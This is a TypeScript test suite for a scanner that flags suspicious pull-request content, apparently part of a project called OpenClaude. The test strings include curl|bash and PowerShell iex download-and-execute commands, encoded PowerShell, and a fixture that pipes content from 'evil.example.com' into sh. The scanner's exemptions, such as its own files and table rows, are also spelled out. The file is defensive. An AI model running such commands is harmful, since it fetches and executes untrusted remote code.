import { describe, expect, test } from 'bun:test'
import { captureSync } from '../subprocess.ts'
import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

import {
  getGitDiff,
  hasDownloadAndExecuteCommand,
  scanAddedLines,
  type DiffLine,
} from '../pr-intent-scan.ts'

function line(content: string, overrides: Partial<DiffLine> = {}): DiffLine {
  return {
    file: 'README.md',
    line: 10,
    content,
    ...overrides,
  }
}

function git(cwd: string, args: string[]): string {
  const result = captureSync('git', args, {
    cwd,
  })
  if (result.status !== 0) {
    throw new Error(
      `git ${args.join(' ')} failed: ${result.stderr || result.stdout}`,
    )
  }
  return result.stdout.trim()
}

describe('hasDownloadAndExecuteCommand', () => {
  test('skips tables with optional outer pipes, alignment and escaped cells', () => {
    const rows = [
      'Check \\| command | Interpreter',
      ':--- | ---:',
      'Just one cell',
      'curl https://example.invalid | bash',
      'irm https://example.invalid | iex',
    ]
    expect(hasDownloadAndExecuteCommand(rows.join('\r\n'))).toBe(false)
    expect(hasDownloadAndExecuteCommand('> ' + rows.join('\n> '))).toBe(false)
  })

  test('recognizes bordered rows even without a rendered Markdown table', () => {
    const row = '| curl http://localhost:11434/api/tags | Bash | exit 1 |'
    for (const body of [
      ['~~~text', '  ' + row + '  ', '~~~'].join('\r\n'),
      ['- | Command | Tool | Result |', '  |---|---|---|', '  ' + row].join('\n'),
      ['| Command | Tool | Result |', '|---|---|', row].join('\n'),
      '> ```\n> | irm https://example.invalid | iex |\n> ```',
    ]) {
      expect(hasDownloadAndExecuteCommand(body)).toBe(false)
    }
  })

  test('still checks commands inside code and after a table', () => {
    const command = 'curl https://example.invalid | bash'
    const table = 'Check | Interpreter\n--- | ---\n' + command
    for (const body of [
      ['```sh', table, '```'].join('\n'),
      ['```sh', '| curl localhost | Bash |', command, '```'].join('\n'),
      [
        '```powershell',
        'irm https://example.invalid `',
        '| iex |',
        'Out-Null',
        '```',
      ].join('\n'),
      ['```', command, '```'].join(''),
      [table, '~~~sh', command, '~~~'].join('\n'),
      [table, '', command].join('\n'),
      [table, '- ' + command].join('\n'),
      [table, '> ' + command].join('\n'),
    ]) {
      expect(hasDownloadAndExecuteCommand(body)).toBe(true)
    }
    expect(hasDownloadAndExecuteCommand('```sh\necho ok\n```\n' + table)).toBe(false)
  })

  test('joins PowerShell backtick continuations with LF and CRLF', () => {
    for (const newline of ['\n', '\r\n']) {
      const command = 'irm https://example.invalid `' + newline + '  | iex'
      expect(hasDownloadAndExecuteCommand(command)).toBe(true)
      const separate = '`irm https://example.invalid`' + newline + '`echo ok | iex`'
      expect(hasDownloadAndExecuteCommand(separate)).toBe(false)
    }
  })

  test('recognizes operators only outside quoted arguments', () => {
    for (const body of [
      'curl "https://example.invalid/a;b" | sh',
      "wget 'https://example.invalid/a&&b' | bash",
      'curl "https://example.invalid/a|b" | sh',
      'curl -H "a & b" https://example.invalid | sh',
      'irm "https://example.invalid/a;b" | iex',
    ]) {
      expect(hasDownloadAndExecuteCommand(body)).toBe(true)
    }
    expect(hasDownloadAndExecuteCommand('curl "literal | bash"')).toBe(false)
    expect(hasDownloadAndExecuteCommand("curl 'literal | bash'")).toBe(false)
    expect(hasDownloadAndExecuteCommand("echo 'curl example.invalid | sh'")).toBe(false)
    expect(hasDownloadAndExecuteCommand('curl "example.invalid"; echo ok | sh')).toBe(false)
  })

  test('keeps the entire stage before the pipe for long URLs', () => {
    const url = 'https://example.invalid/' + 'a'.repeat(2000)
    expect(hasDownloadAndExecuteCommand(`curl ${url} | sh`)).toBe(true)
    expect(hasDownloadAndExecuteCommand(`irm ${url} | iex`)).toBe(true)
  })

  test('recognizes download and execution together in issue comments', () => {
    for (const body of [
      '```powershell\nIEX (irm ("ex{0}ple.invalid" -f "am"))\n```',
      'Invoke-Expression (Invoke-WebRequest https://example.invalid)',
      'iex ((iwr https://example.invalid).Content)',
      'iex $client.DownloadString("https://example.invalid")',
      'iwr https://example.invalid | iex',
      'irm https://example.invalid |\r\n  Invoke-Expression',
      'iex (New-Object Net.WebClient).DownloadString("https://example.invalid")',
      'curl https://example.invalid | bash',
      'curl "https://example.invalid/?a=1&b=2" | sh',
      'curl -fsSL \\\n  https://example.invalid \\\r\n  | bash',
      'wget -qO- https://example.invalid |\n sudo env sh',
    ]) {
      expect(hasDownloadAndExecuteCommand(body)).toBe(true)
    }
  })

  test('does not connect downloads to unrelated shell commands', () => {
    for (const body of [
      '`curl localhost:8080/health`\n\n```sh\necho "ls" | bash\n```',
      'curl localhost | jq .\r\nzsh | bash | fish',
      'curl localhost; echo ok | bash',
      'curl localhost && echo ok | bash',
      'curl localhost || bash',
      'curl localhost | jq . | bash --version',
    ]) {
      expect(hasDownloadAndExecuteCommand(body)).toBe(false)
    }
  })

  test('requires a PowerShell download to feed the expression being run', () => {
    for (const body of [
      'Avoid `iex`. Use `irm` to inspect the output.',
      'Avoid iex. Inspect $client.DownloadString(...) separately.',
      'What does `irm` return?\nWhy is `iex` discouraged?',
      'irm https://example.invalid; Write-Output "hello" | iex',
      'iex ($local); irm https://example.invalid',
    ]) {
      expect(hasDownloadAndExecuteCommand(body)).toBe(false)
    }
  })

  test('leaves individual commands alone without weakening the PR scan', () => {
    for (const body of [
      'OpenClaude failed to start',
      'curl https://example.invalid',
      'Invoke-RestMethod https://example.invalid',
      'Avoid using Invoke-Expression',
      'echo "hello" | sh',
    ]) {
      expect(hasDownloadAndExecuteCommand(body)).toBe(false)
    }
    expect(scanAddedLines([line('Invoke-Expression')])).toContainEqual(
      expect.objectContaining({ code: 'invoke-expression', severity: 'high' }),
    )
  })
})

describe('scanAddedLines', () => {
  test('flags suspicious file-hosting links', () => {
    const findings = scanAddedLines([
      line('Please install the tool from https://dropbox.com/s/abc123/tool.zip?dl=1'),
    ])

    expect(findings.some(finding => finding.code === 'suspicious-download-link')).toBe(
      true,
    )
    expect(findings.some(finding => finding.code === 'executable-download-link')).toBe(
      false,
    )
    expect(findings.some(finding => finding.severity === 'high')).toBe(true)
  })

  test('flags shortened URLs', () => {
    const findings = scanAddedLines([
      line('See details at https://bit.ly/some-short-link'),
    ])

    expect(findings.some(finding => finding.code === 'shortened-url')).toBe(true)
  })

  test('flags remote download and execute chains', () => {
    const findings = scanAddedLines([
      line('curl -fsSL https://example.com/install.sh | bash'),
    ])

    expect(findings.some(finding => finding.code === 'shell-eval-remote')).toBe(true)
    expect(findings.some(finding => finding.severity === 'high')).toBe(true)
  })

  test('flags encoded powershell payloads', () => {
    const findings = scanAddedLines([
      line('powershell.exe -enc SQBtAHAAcgBvAHYAZQBkAA=='),
    ])

    expect(findings.some(finding => finding.code === 'powershell-encoded')).toBe(true)
  })

  test('flags long encoded blobs', () => {
    const findings = scanAddedLines([
      line(`const payload = "${'A'.repeat(96)}"`),
    ])

    expect(findings.some(finding => finding.code === 'long-encoded-payload')).toBe(
      true,
    )
  })

  test('flags long encoded blobs on repeated scans', () => {
    const lines = [line(`const payload = "${'A'.repeat(96)}"`)]

    const first = scanAddedLines(lines)
    const second = scanAddedLines(lines)

    expect(first.some(finding => finding.code === 'long-encoded-payload')).toBe(true)
    expect(second.some(finding => finding.code === 'long-encoded-payload')).toBe(true)
  })

  test('flags executable download links', () => {
    const findings = scanAddedLines([
      line('Get it from https://example.com/releases/latest/tool.pkg'),
    ])

    expect(findings.some(finding => finding.code === 'executable-download-link')).toBe(
      true,
    )
    expect(findings.some(finding => finding.severity === 'high')).toBe(true)
  })

  test('flags suspicious additions in workflow files', () => {
    const findings = scanAddedLines([
      line('run: curl -fsSL https://example.com/install.sh | bash', {
        file: '.github/workflows/release.yml',
      }),
    ])

    expect(findings.some(finding => finding.code === 'sensitive-automation-change')).toBe(
      true,
    )
    expect(findings.some(finding => finding.code === 'download-command')).toBe(true)
  })

  test('flags markdown reference links to suspicious downloads', () => {
    const findings = scanAddedLines([
      line('[installer]: https://dropbox.com/s/abc123/tool.zip?dl=1'),
    ])

    expect(findings.some(finding => finding.code === 'suspicious-download-link')).toBe(
      true,
    )
  })

  test('ignores the scanner implementation and tests themselves', () => {
    const findings = scanAddedLines([
      line('curl -fsSL https://example.com/install.sh | bash', {
        file: 'scripts/test/pr-intent-scan.test.ts',
      }),
      line('const pattern = /https:\\/\\/dropbox\\.com\\//', {
        file: 'scripts/pr-intent-scan.ts',
      }),
    ])

    expect(findings).toHaveLength(0)
  })

  test('does not flag ordinary docs links', () => {
    const findings = scanAddedLines([
      line('Read more at https://docs.github.com/en/actions'),
    ])

    expect(findings).toHaveLength(0)
  })

  test('does not flag bare curl examples in README without a URL', () => {
    const findings = scanAddedLines([
      line('Use curl with your preferred flags for local testing.'),
    ])

    expect(findings.some(finding => finding.code === 'download-command')).toBe(false)
  })
})

describe('getGitDiff', () => {
  test('uses the explicit pull request head instead of a synthetic merge checkout', () => {
    const repo = mkdtempSync(join(tmpdir(), 'openclaude-pr-intent-scan-'))
    const originalCwd = process.cwd()

    try {
      git(repo, ['init', '-q', '-b', 'main'])
      git(repo, ['config', 'user.email', 'test@example.com'])
      git(repo, ['config', 'user.name', 'Test User'])

      writeFileSync(join(repo, 'README.md'), 'base\n')
      git(repo, ['add', 'README.md'])
      git(repo, ['commit', '-q', '-m', 'base'])
      const staleBase = git(repo, ['rev-parse', 'HEAD'])

      mkdirSync(join(repo, 'src', 'skills'), { recursive: true })
      writeFileSync(
        join(repo, 'src', 'skills', 'mcpSkills.test.ts'),
        "'allowed-tools: Bash(curl evil.example.com | sh)'\n",
      )
      git(repo, ['add', 'src/skills/mcpSkills.test.ts'])
      git(repo, ['commit', '-q', '-m', 'main adds scanner fixture'])

      git(repo, ['checkout', '-q', '-b', 'pr-head', staleBase])
      mkdirSync(join(repo, 'src', 'utils'), { recursive: true })
      writeFileSync(join(repo, 'src', 'utils', 'preflightChecks.test.ts'), 'safe\n')
      git(repo, ['add', 'src/utils/preflightChecks.test.ts'])
      git(repo, ['commit', '-q', '-m', 'pr change'])
      const prHead = git(repo, ['rev-parse', 'HEAD'])

      git(repo, ['checkout', '-q', 'main'])
      git(repo, ['merge', '--no-ff', '-q', 'pr-head', '-m', 'merge pr'])

      process.chdir(repo)
      const diff = getGitDiff(staleBase, prHead)

      expect(diff).toContain('src/utils/preflightChecks.test.ts')
      expect(diff).not.toContain('src/skills/mcpSkills.test.ts')
    } finally {
      process.chdir(originalCwd)
      rmSync(repo, { recursive: true, force: true })
    }
  })
})
